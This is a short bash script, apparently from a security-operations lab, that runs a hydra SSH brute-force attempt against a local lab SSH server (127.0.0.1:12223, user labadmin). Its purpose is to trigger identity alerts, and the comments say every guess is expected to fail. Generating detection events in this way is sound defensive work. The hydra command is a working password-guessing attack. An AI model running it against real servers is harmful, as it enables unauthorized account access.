#!/usr/bin/env bash
# 暴破 campaign —— hydra → lab sshd(2223)（identity 告警：5710/5712）
# 打 127.0.0.1（sshd ListenAddress 0.0.0.0 覆盖）；wordlist 不含真实口令，预期全失败
set -uo pipefail
WL=/mnt/workspace/soc-lab/bin/attacks/wordlist.txt
echo "[attack] hydra ssh -> 127.0.0.1:12223 user=labadmin (预期全失败)"
hydra -l labadmin -P "$WL" -t 4 -w 3 "ssh://127.0.0.1:12223" || true
